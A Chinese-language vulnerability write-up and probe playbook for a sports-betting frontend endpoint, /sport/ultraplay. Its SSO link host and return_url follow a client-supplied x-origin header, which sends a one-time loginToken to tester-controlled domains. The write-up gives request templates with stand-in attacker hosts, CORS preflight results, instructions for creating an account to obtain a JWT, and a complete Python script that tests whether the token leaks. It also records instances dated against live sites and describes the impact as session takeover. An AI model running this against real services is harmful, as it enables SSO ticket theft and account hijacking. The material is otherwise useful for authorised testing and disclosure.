# flex 系前台体育 SSO 链接域由 x-origin 完全驱动（登录态一次性 loginToken 随之外发）

## 一句话
`POST /{locale}/sport/ultraplay` 返回的体育 SSO 链接，其 **UltraPlay 子域 host**、**scheme/端口**、
**return_url** 全部由客户端可控的 `x-origin` 请求头拼接生成：服务端不做 scheme/host 白名单、
不做实体化、也不校验 `x-origin` 与 `Host` 是否一致。**登录态下同一条链接还携带一次性 `loginToken`**，
因此这条缺陷从「链接域可控」升级为「**一次性 SSO 票据投递到验证者可控子域**」。
该端点 CORS 为 `Allow-Origin: *` 且显式放行 `x-origin` 自定义头。

## 拼接逻辑（实测反推，逐字节吻合）
```
"https://ultraplay." + host(x-origin)                      # 只取 host（userinfo 丢弃）；scheme/端口取 x-origin 原值
  + "/UI/ExternalLogin?deviceType=desktop"
  + "&language=" + <locale 对应区域码，如 en-GB / en-IE>
  + ["&loginToken=" + <一次性 UUID>]                        # 仅登录态出现
  + "&oddformat=Decimal"
  + "&return_url=" + urlencode(x-origin + "/" + <locale> + "/")   # 原值拼接，path 段不规整（可出现 /sub//en/）
  + "&viewFormat=European"
```

## 前置条件
- **信道：必须直连**。`curl --noproxy '*'`；Python 用 `urllib.request.ProxyHandler({})` 或
  `requests(trust_env=False)`。走本机/平台代理是本面最常见的假阴性来源（`000` / TLS EOF / 边缘改道）。
- **账号（仅登录态格子需要）**：自建号即可。`POST /{locale}/User/create`，body 至少含
  `accept:true`、`currency`、`country`、`fast_registration`，**响应头 `authorization` 即 JWT**，
  不需要再走登录。零凭据也能跑通同一拼接路径，只是响应里没有 `loginToken`。
- **固定头**：`Content-Type: application/json`、`x-origin: <值>`、`x-tz: -60`、桌面 Chrome UA、
  `Accept-Language` 与 locale 对齐；body `{"mode":"real"}`。
- **locale 前缀按站点实际**（`en` / `en-ie` / ...），前缀错会 404 或返回空 JSON。
- 每格间隔 ≥4s，串行。

## 请求模板

### A 基线（登录态，必须）
```
POST /en/sport/ultraplay HTTP/1.1
Host: flex.<主机>
Content-Type: application/json
x-origin: https://<主域>
x-tz: -60
Authorization: Bearer <SELF_JWT>

{"mode":"real"}
```
→ `200 / 246B`
```json
{"result":{"url":"https://ultraplay.<主域>/UI/ExternalLogin?deviceType=desktop&language=en-GB&loginToken=<REDACTED-UUID>&oddformat=Decimal&return_url=https%3A%2F%2F<主域>%2Fen%2F&viewFormat=European"}}
```

### B / C 实验（两个互不相同的自控域，同一 JWT）
```
x-origin: https://atk1.example   → 200 / 247B，host=ultraplay.atk1.example，return_url=https://atk1.example/...，loginToken 照样下发
x-origin: https://atk2.example   → 200 / 249B（长度随头长度变），host=ultraplay.atk2.example，return_url 跟随，loginToken 照样下发
```
实测形态（x-origin 带 path 段时）：
```
return_url=https%3A%2F%2Fatk1.example%2Fsub%2F%2Fen%2F   # https://atk1.example/sub//en/，双斜杠说明原值拼接未规整
```

### D scheme / 端口采纳
```
x-origin: http://atk3.example:8443
→ 200 / 248B
{"result":{"url":"http://ultraplay.atk3.example:8443/UI/ExternalLogin?...&loginToken=<REDACTED-UUID>&...&return_url=http%3A%2F%2Fatk3.example%3A8443%2Fen%2F&..."}}
```
→ scheme 与端口都跟着头走，不做降级/白名单。

### E userinfo 混淆（界定"可控到哪一层"）
```
x-origin: https://<主域>@atk4.example
→ 200 / 249B
```
- `ExternalLogin` 段**只取 host** —— netloc 里的 userinfo 被丢弃，所以不能把服务商域整体换成验证者根域；
- `return_url` **原样保留 userinfo** —— `urlsplit(return_url).hostname == atk4.example`，
  浏览器实际落地的是**验证者根域**。

### F 零凭据
```
POST /en/sport/ultraplay
Content-Type: application/json
x-origin: https://atk5.example
x-tz: -60

{"mode":"real"}
```
→ `200`，URL 同样指向 `https://ultraplay.atk5.example/UI/ExternalLogin?...&return_url=https%3A%2F%2Fatk5.example%2Fen%2F...`，
**但不含 loginToken**（约 183B 形态）。证明缺陷在链接构造层，不在权限层。

### G CORS 预检（放大可利用性）
```
OPTIONS /en/sport/ultraplay
Host: flex.<主机>
Origin: https://evil.example
Access-Control-Request-Method: POST
Access-Control-Request-Headers: authorization,x-origin,content-type
```
→ `HTTP/2 204`
```
access-control-allow-origin: *
access-control-allow-methods: GET,HEAD,PUT,POST,DELETE,PATCH
access-control-allow-headers: Authorization,Content-Length,content-type,x-origin,x-connection-id,x-tz,x-affiliate-tag
```
→ 任意第三方源可直接携带 `x-origin` 发起并读取响应，头注入不需绕过预检。

### H 方法维度
`GET / PUT / PATCH / DELETE /en/sport/ultraplay` 均 `200` 且同样下发 `loginToken`
（不绑定 POST，网关把所有方法路由到同一 handler；仍按串行、低频发送）。

## 判据（四条同时满足才算成立）
1. 基线 `urlsplit(url).hostname == "ultraplay." + <主域>`，`return_url == https://<主域>/<locale>/`；
2. 两个**互不相同**的自控域实验格，`hostname` 变成 `ultraplay.atkN.example`、`return_url` 逐字节变成
   `https://atkN.example/...`（含 path/userinfo 原样保留）；
3. 同 body 仅换头时响应长度/md5 各不相同（实测 246/247/248/249B），排除 CDN 缓存与"只是 token 变了"；
4. 登录态三格都出现 `loginToken` 且值每次不同 ⇒ **一次性票据外发成立**。
   零凭据格无 `loginToken` 属正常，不要因此判死。

## 影响
- **登录态（核心）**：响应里的 `loginToken` 是一次性 SSO 票据，被拼进验证者可控的
  `ultraplay.<atk>` 子域 URL，且 `return_url` 指向验证者域。验证者只要能让该子域解析到自己
  （自建 DNS 记录 / 供应商泛解析 / 子域接管），即可收票并完成体育 SSO 流程 ⇒ 账号会话接管链。
- **未登录态**：可做供应商登录页钓鱼（伪造 `ultraplay.<atk>`）与 SSO 回跳劫持。
- **CORS `*` + 放行 `x-origin`**：任意网页可跨源发起并读回该链接，钓鱼/诱导可纯前端完成。
- 同族关系：本站 `x-origin` 还驱动事务邮件的恢复/验证链接与充值 `return_urls`；
  本条是该族中**唯一把 host 维度也拼进去**、且**能把一次性票据送出域**的落点。

## 失败时的常见原因（按概率排序）
1. **走了代理** → `000` / TLS EOF / 被边缘改道。必须 `ProxyHandler({})` 或 `curl --noproxy '*'`。
2. **locale 前缀不对** → 404 或空 JSON；默认按站点实际 locale 试 `en` / `en-ie`。
3. **没带有效 JWT** → 只看到无 `loginToken` 的形态，容易误判"票据不外发"。先用 `/User/create` 现取 JWT。
4. **服务端已加 host 白名单** → A/B/C 三格 `url` 完全相同、`return_url` 不随头变化 ⇒ **本条证伪**，
   转其它落点，不要硬报。
5. **body / x-tz 缺失** → 4xx，但通常仍能看到拼接结果，别因此判死。
6. **只看响应体不看 `return_url` 的 hostname** → 会漏判 userinfo 语义，把"整域替换"写错。

## 证伪条件
目标对 `x-origin` 做 scheme/host 白名单校验、或改成服务端配置域 + 只取 path 后再拼
`host` 与 `return_url`，使上述两处不再随客户端头变化 ⇒ 本条失效。

## 完整脚本（另存为 flex_xorigin_ultraplay_login_token.py）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""flex 系前台 /sport/ultraplay：x-origin 驱动 SSO 链接域 + 登录态 loginToken 外发判定"""
import argparse, json, ssl, sys, time, urllib.parse, urllib.request

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


def probe(host, locale, xorigin, jwt=None, method="POST", tz="-60", timeout=25):
    url = "%s/%s/sport/ultraplay" % (host.rstrip("/"), locale.strip("/"))
    data = json.dumps({"mode": "real"}).encode()
    req = urllib.request.Request(url, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    req.add_header("x-origin", xorigin)
    req.add_header("x-tz", tz)
    req.add_header("User-Agent", UA)
    req.add_header("Accept-Language", locale)
    if jwt:
        req.add_header("Authorization", "Bearer " + jwt)
    op = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 强制直连
    with op.open(req, timeout=timeout, context=ssl.create_default_context()) as r:
        raw = r.read()
        return r.status, len(raw), raw


def parse(raw):
    try:
        u = json.loads(raw.decode("utf-8", "replace"))["result"]["url"]
    except Exception:
        return None
    sp = urllib.parse.urlsplit(u)
    q = urllib.parse.parse_qs(sp.query)
    ret = q.get("return_url", [""])[0]
    return {
        "url": u,
        "scheme": sp.scheme,
        "host": sp.hostname,
        "port": sp.port,
        "return_url": ret,
        "return_host": urllib.parse.urlsplit(ret).hostname if ret else None,
        "login_token": q.get("loginToken", [""])[0],
    }


def show(tag, xorigin, status, size, raw):
    info = parse(raw)
    print("[%s] x-origin=%s -> HTTP %s / %dB" % (tag, xorigin, status, size))
    if not info:
        print("      !! 取不到 result.url（端点/locale/方法不对）")
        return None
    print("      scheme=%s host=%s port=%s" % (info["scheme"], info["host"], info["port"]))
    print("      return_url=%s (hostname=%s)" % (info["return_url"], info["return_host"]))
    print("      loginToken=%s" % ("<PRESENT len=%d>" % len(info["login_token"]) if info["login_token"] else "<ABSENT>"))
    return info


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True, help="flex 主机，如 https://flex.example.com")
    ap.add_argument("--main", required=True, help="官方主域，如 example.com")
    ap.add_argument("--locale", default="en")
    ap.add_argument("--jwt", help="自建号 JWT（登录态格子）；不给则只跑零凭据格")
    ap.add_argument("--own", help="自控域 1")
    ap.add_argument("--own2", help="自控域 2")
    ap.add_argument("--own3", help="自控域 3（可选，scheme/端口格）")
    ap.add_argument("--pace", type=float, default=4.5)
    a = ap.parse_args()

    main_x = "https://" + a.main.strip("/").split("/")[0]
    base = show("A-基线", main_x, *probe(a.host, a.locale, main_x, a.jwt))
    if not base:
        return 2

    results = [base]
    for tag, dom in (("B", a.own), ("C", a.own2)):
        if not dom:
            continue
        time.sleep(a.pace)
        x = "https://" + dom.strip("/")
        results.append(show("%s-实验" % tag, x, *probe(a.host, a.locale, x, a.jwt)))

    if a.own3:
        time.sleep(a.pace)
        x = "http://" + a.own3.strip("/") + ":8443"
        show("D-scheme/port", x, *probe(a.host, a.locale, x, a.jwt))

    if a.own and a.own2 and len(results) >= 3:
        w1, w2 = a.own.strip("/"), a.own2.strip("/")
        ok_host = results[1]["host"] == "ultraplay." + w1 and results[2]["host"] == "ultraplay." + w2
        ok_ret = results[1]["return_host"] == w1 and results[2]["return_host"] == w2
        ok_token = all(r["login_token"] for r in results)
        print("\n判据: host 跟随=%s ; return_url 跟随=%s ; 三格 loginToken 全在场=%s"
              % (ok_host, ok_ret, ok_token if a.jwt else "N/A(未带 JWT)"))
        print("结论: %s" % ("成立——x-origin 驱动 SSO 链接域%s"
                            % ("，且一次性 loginToken 外发" if (a.jwt and ok_token) else "")
                            if (ok_host and ok_ret) else
                            "不成立——两处未随 x-origin 变化，疑似有 host 白名单，本条证伪"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

## 落盘建议
每格保存原始 JSON（响应体 + Content-Length + md5 + 时间戳 + 请求头快照），命名
`probe_xorigin_<tag>.json`，便于事后 diff、跨站点对比与二次复核。

## 历史实例（同族，已验证）
- **实例 1（2026-11-09，flex.&lt;域A&gt;，未登录态）**：4 格。基线 183B/md5 `23ec9ef79d497ed70296d4308e4835`；
  两个自控域各 197B 且 md5 不同，host 与 return_url 双跟随；userinfo 格 209B 确认
  「ExternalLogin 只取 host、return_url 原样保留 userinfo」。当时**未闭合登录态 loginToken 格子**。
- **实例 2（2026-11-10，flex.&lt;域B&gt;，登录态）**：基线 246B 带 loginToken；换两个自控域后
  247B/249B，host 与 return_url 同时跟随、loginToken 照样下发 ⇒ **本条目核心结论（票据外发）闭合**。
  另补 scheme/端口采纳（248B）、零凭据（无 token 形态）、CORS `*` + 放行 `x-origin`、
  GET/PUT/PATCH/DELETE 同 handler 四格。